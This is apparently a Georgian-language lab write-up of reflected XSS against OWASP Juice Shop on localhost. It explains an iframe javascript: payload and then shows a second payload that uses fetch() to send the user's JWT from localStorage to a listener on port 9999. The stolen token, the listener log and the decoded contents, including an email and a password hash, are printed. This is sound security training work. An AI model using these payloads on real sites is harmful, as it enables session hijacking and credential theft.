cross side scripting - მოწყვლადობა რომელიც შემტევს საშუალებას აძლევს შეიყვანონ მავნე სკრიპტები აპლიკაციაში.

საიტი არ ახდენს მომხმარებლის მიერ საძიებო ველში შეყვანილი ინფორმაციის ვალიდაციას

![[Pasted image 20261202124545.png]]

http://localhost:3000/#/search?q=%3Ciframe%20src%3D%22javascript:alert(%60xss%60)%22%3E

ეს payload სამი ნაწილისგან შედგება. განვიხილოთ თითოეული:

```html
<iframe src="javascript:alert(`xss`)">
```

**1. `<iframe>`**: HTML ელემენტი, რომელიც გვერდის შიგნით სხვა გვერდს ან დოკუმენტს აჩვენებს, თითქოს ფანჯარაში ფანჯარა იყოს. ბრაუზერი iframe-ის შექმნისთანავე ცდილობს `src`-ში მითითებული მისამართის ჩატვირთვას. თქვენგან არც დაკლიკება სჭირდება და არც სხვა მოქმედება.

**2. `src="javascript:..."`**: ჩვეულებრივ `src`-ში წერია `https://...`, მაგრამ `javascript:` სპეციალური **URI სქემაა**. ის ბრაუზერს ეუბნება, რომ რამის ჩატვირთვის ნაცვლად ორწერტილის შემდეგ მოცემული ტექსტი JavaScript კოდად შეასრულოს. ამიტომ ქსელური მოთხოვნა არ იქმნება და Burp-ში არაფერი ჩანს.

**3. `alert(`xss`)`**: JavaScript ფუნქცია, რომელიც ეკრანზე ამოსახტომ ფანჯარას აჩენს ტექსტით „xss". ეს უვნებელი „დამადასტურებელი" კოდია, რომელიც მხოლოდ იმას აჩვენებს, რომ თქვენი კოდი შესრულდა. რეალური თავდამსხმელი აქ cookie-ების მოპარვას ან სხვა მავნე მოქმედებას ჩასვამდა.

**რატომ backtick-ები (`` ` ``) და არა ჩვეულებრივი ბრჭყალები?** `src` ატრიბუტის მნიშვნელობა უკვე ორმაგ ბრჭყალებშია (`"..."`). შიგნით კიდევ რომ `"xss"` დაწეროთ, HTML ჩათვლიდა, რომ ატრიბუტი იქ დასრულდა, და კოდი გაფუჭდებოდა. Backtick-ები JavaScript-ში სტრიქონის მესამე სახეა (template literal) და ამ კონფლიქტს თავს არიდებს.

**რატომ iframe და არა უბრალოდ `<script>`?** როცა HTML `innerHTML`-ით ჩაისმება, ბრაუზერი მასში არსებულ `<script>` ტეგებს **არ ასრულებს**. ეს HTML5-ის სპეციფიკაციაშია ჩადებული. iframe ამ შეზღუდვას გვერდს უვლის, რადგან კოდს მისი `src` ასრულებს და არა `<script>` ტეგი. იმავე მიზეზით ხშირად `<img src=x onerror=alert(1)>`-საც იყენებენ. 

**თანმიმდევრობა Juice Shop-ში:**

1. Angular URL-იდან კითხულობს `q`-ს;
2. მისი მნიშვნელობა სანიტიზაციის გარეშე ჩაისმება `innerHTML`-ში;
3. ბრაუზერი ქმნის `<iframe>` ელემენტს;
4. iframe ცდილობს `src`-ის ჩატვირთვას და ასრულებს `javascript:` კოდს;
5. ჩნდება `alert` ფანჯარა.

## XSS მომხმარებლის მონაცემები


იგივე მეთოდზე დაფუძნებით შევიძლია მომხმარებლის მონცემების მოპოვება

![[Pasted image 20261202134032.png]]

![[Pasted image 20261202135223.png]]

payload - <iframe src="javascript:fetch('http://localhost:9999/?d='+encodeURIComponent(localStorage.getItem('token')))">

ვქმნით listener-ს ტერმინალში(python3 -m http.server 9999)

Serving HTTP on 0.0.0.0 port 9999 (http://0.0.0.0:9999/) ...
127.0.0.1 - - [02/Dec/2026 13:36:44] "GET /?d=eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoyNiwidXNlcm5hbWUiOiIiLCJlbWFpbCI6Imphbm9hbmFuaWR6ZUB2YWkiLCJwYXNzd29yZCI6IjZlYmU3NmM5ZmI0MTFiZTk3YjNiMGQ0OGI3OTFhN2M5Iiwicm9sZSI6ImN1c3RvbWVyIiwiZGVsdXhlVG9rZW4iOiIiLCJsYXN0TG9naW5JcCI6IjAuMC4wLjAiLCJwcm9maWxlSW1hZ2UiOiIvYXNzZXRzL3B1YmxpYy9pbWFnZXMvdXBsb2Fkcy9kZWZhdWx0LnN2ZyIsInRvdHBTZWNyZXQiOiIiLCJpc0FjdGl2ZSI6dHJ1ZSwiY3JlYXRlZEF0IjoiMjAyNi0xMS0xNyAxOTo1OTo0My4xNjIgKzAwOjAwIiwidXBkYXRlZEF0IjoiMjAyNi0xMS0xNyAyMDowMTo0OC43MDcgKzAwOjAwIiwiZGVsZXRlZEF0IjpudWxsfSwiYmlkIjo2LCJpYXQiOjE3OTQ5NDU3MzZ9.aFSGCPWuOSQjqbOgVgGFuwhesyfxZReyPRIs9OJ801YawSsM1vDbl9OrnlFf2M_OmiocRYpevhG7dVPkXP3h1lrvSMzngDWg_1ZkNCRFrSG_1qphv_9UpJAvGjihCY8pnv4eQPxFi0-hidzDx3CUVLSDx_5hUUnUEPpbjCNQfjE HTTP/1.1" 200 -

შემდეგ ამ ტოკენს გავშიფრავთ jwt.io-ზე


{
  "data": {
    "id": 26,
    "username": "",
    "email": "janoananidze@vai",
    "password": "6ebe76c9fb411be97b3b0d48b791a7c9",
    "role": "customer",
    "deluxeToken": "",
    "lastLoginIp": "0.0.0.0",
    "profileImage": "/assets/public/images/uploads/default.svg",
    "totpSecret": "",
    "isActive": true,
    "createdAt": "2026-11-17 19:59:43.162 +00:00",
    "updatedAt": "2026-11-17 20:01:48.707 +00:00",
    "deletedAt": null
  },
  "bid": 6,
  "iat": 1794945736
}



